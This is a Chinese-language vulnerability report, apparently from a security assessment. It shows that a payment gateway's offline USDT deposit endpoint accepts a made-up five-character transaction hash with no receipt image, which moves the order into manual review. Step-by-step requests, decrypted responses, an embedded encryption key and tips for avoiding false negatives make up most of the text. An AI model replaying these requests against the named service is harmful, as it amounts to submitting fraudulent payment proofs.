# df 线 OFFLINE/USDT 充值凭证真实性零校验

## 1. 结论

`POST /df-client/payment/deposit/order/crypto` 的校验只有**订单状态前置**（只接受 orderStatus=2 待支付），对提交的链上凭证**没有任何内容校验**：

- `cryptoHashId` 无格式 / 长度 / 字符集校验，任意字符串原样落库；
- 本渠道 `cryptoReceiptType="2"` 时本应硬前置的 `cryptoImage`（凭证图）可以完全不传；
- 不校验链上真实性、不去重、不与收款地址/金额对交叉核对。

效果：客户端凭空构造 5 位字符串即可让充值单通过全部自动化校验，订单状态 `2(待支付) → 0(待审核)`，且进入待审核后**超时关单被跳过**（超过 expiredAt 仍停在 0）。余额与到账字段零变化，故为零转账把充值单推入人工审核队列；是否最终入账取决于人工审核这一外部环节（本轮未自证）。

## 2. 前置条件

- **身份**：有效会员 JWT，`Authorization: <JWT>` 用**原值不加 Bearer**；站内自助注册即可取得。
- **固定头**：`M: AA88`、`Ct: 2`、`x-sys: 1`。
- **加密契约**：请求体 = `AES-128-CBC-Pkcs7(key=IV=64xiq4pD8WQPKlG0)` 的 base64；另需 token 信封头（HMAC-SHA1 `sign`、`nonce`、`timestamp`）。响应同为密文，用同一 key 解密后判读。
- **订单**：一笔 `orderStatus=2` 的 `OFFLINE / USDT_PAY` 充值订单，须在 createdAt 后 300000ms（5 分钟）内提交，超时会被 consumer 自动置 6。
- **通道**：`curl -k --noproxy '*'` 直连（该域证书过期；走平台代理会造成假阴性）。

## 3. 复现步骤

### 0) 建单：金额对必须满足 amount = coinAmount × 6.76

```http
POST https://gw.aolantu.cn/df-client/payment/deposit/order/create
Content-Type: application/json
M: AA88
Ct: 2
x-sys: 1
Authorization: <member JWT>

{"onOffLine":"OFFLINE","payTypeCode":"USDT_PAY","payChannelId":"1697210256668549122","amount":99.98,"coinAmount":14.79}
```

```
HTTP 200 / 640B；解密
{"code":200,"success":true,"body":{"id":"2120356280564015105","orderNo":"2120356280559820801","payUrl":null,
 "offlineConfig":{"chainName":"TRC20 channel0","address":"<收款地址>","usdtRate":6.76,
                  "unitMinLimit":10,"unitMaxLimit":10000000}}}
```

### 1) 基线：确认订单待支付、无任何凭证

```http
POST https://gw.aolantu.cn/df-client/payment/deposit/page/query
M: AA88 / Ct: 2 / x-sys: 1 / Authorization: <member JWT>

{"pageNo":1,"pageSize":10}
```

```
HTTP 200 / 2668B；解密 → 该单 orderStatus=2、depositAmount=99.98、actualAmount=99.98、
exchangeRate=6.76、coinAmount=14.79、cryptoHashId=null、cryptoImage=null、
expiredAt = createdAt + 300000
```

> 注意 `actualAmount` 在建单时即等于 `depositAmount`，**不是**到账后才写，别把它当上分证据。

### 2) 核心：伪造 5 位哈希 + 不提供凭证图

```http
POST https://gw.aolantu.cn/df-client/payment/deposit/order/crypto
Content-Type: application/json
M: AA88 / Ct: 2 / x-sys: 1 / Authorization: <member JWT>

{"orderId":"2120356280564015105","cryptoHashId":"zzf01"}
```

```
HTTP 200 / 1216B；解密
{"code":200,"success":true,"body":{"id":"2120356280564015105","cryptoHashId":"zzf01","cryptoImage":null,
 "orderStatus":0,"depositAmount":99.98,"exchangeRate":6.76,"lastUpdatedAt":1794367323510}}
```

`cryptoHashId` 原样落库为 `"zzf01"`、`cryptoImage` 为 null、状态 2→0。

### 3) 复核：状态停在待审核、余额零变化

```http
POST https://gw.aolantu.cn/df-client/payment/deposit/page/query  （同上体）
POST https://gw.aolantu.cn/df-client/balance/allBalance
{}
```

```
page/query 三次（提交后立即 / 约 60s / 超过 expiredAt 之后）密文一致：
  orderStatus 恒 0、actualAmount 恒 99.98、cryptoHashId 恒 "zzf01"、lastUpdatedBy=null、failReason=null
allBalance 两次密文一致：
  {"balance":0.0,"safeBalance":0.0,"freezeBalance":0.0}
```

⇒ 未上分；已过 expiredAt 仍未被超时关单（进入待审核后超时关单被跳过）。

### 4) 负对照：状态机前置确实存在

```http
POST https://gw.aolantu.cn/df-client/payment/deposit/order/crypto
{"orderId":"<另一笔 orderStatus=6 的超时取消单>","cryptoHashId":"zzf02"}
```

```
HTTP 200 / 128B
{"body":null,"msg":"该支付订单状态不匹配!","code":4603,"success":false}
```

⇒ handler 有订单状态前置（只收 2/待支付），缺陷精确落在「凭证内容真实性/完整性校验缺失」这一层，排除「任何订单都能提交」的过度解读。

## 4. 状态字典（判读依据，取自前端 bundle）

```
存款 ed = {0:"待审核",1:"锁定",2:"待支付",4:"拒绝入款",5:"订单成功",6:"订单失败"}
取款 td = {0:"待审核",1:"出款锁定中",2:"待支付",3:"渠道支付失败",4:"拒绝出款",5:"订单成功",6:"订单失败"}
```

`2 → 0` = 待支付 → 待审核，**不是**订单成功。

## 5. 判据汇总

| 判据 | 期望 |
|---|---|
| 建单金额对 | amount = coinAmount × 汇率（6.76），否则被金额校验拦 |
| 基线 | orderStatus=2、cryptoHashId=null、cryptoImage=null、5 分钟窗口 |
| 提交伪造哈希 | code=200、success=true、cryptoHashId 原样回显、orderStatus=0 |
| 缺 cryptoImage | 不拦、不报错 |
| 余额 | allBalance 逐字节不变（未上分） |
| 负对照（orderStatus=6） | code=4603「该支付订单状态不匹配!」 |

## 6. 失败常见原因（假阴性排查）

1. **走了平台代理** → 请求/响应被改写或直接失败；必须 `--noproxy '*'`。
2. **没加 `-k`** → 该宿主证书过期，TLS 直接失败。
3. **金额对不合法**（amount ≠ coinAmount × 6.76）→ 建单阶段就被拒，拿不到 orderStatus=2 的单。
4. **超过 5 分钟窗口** → 单被 consumer 置 6，提交回 4603。
5. **头/信封不完整**（缺 M/Ct/x-sys、sign/nonce/timestamp，或 key 用错）→ 解密失败或鉴权失败。
6. **只看 actualAmount 判断上分**：它建单时即预置等于 depositAmount，必须看 allBalance 与 orderStatus 是否到 5。

## 7. 边界与证伪

- **observed**：无需任何真实链上转账，客户端凭空构造 5 位字符串即可让充值单通过全部自动化校验进入人工审核队列，凭证图亦可缺席。
- **未自证（故不上调 high）**：余额与 actualAmount 均未变、订单停在 0/待审核未到 5/订单成功，实际入账需要人工审核放行，本轮未取得任何审核侧证据。
- **证伪条件**：① 若后续复核发现该单被系统自动置为 5/订单成功 且 allBalance 出现 +99.98，应上调为真实上分；② 若对另一笔新单提交 cryptoHashId 时被要求必填 cryptoImage 或回「哈希格式/校验失败」类业务码，则「零校验」不成立。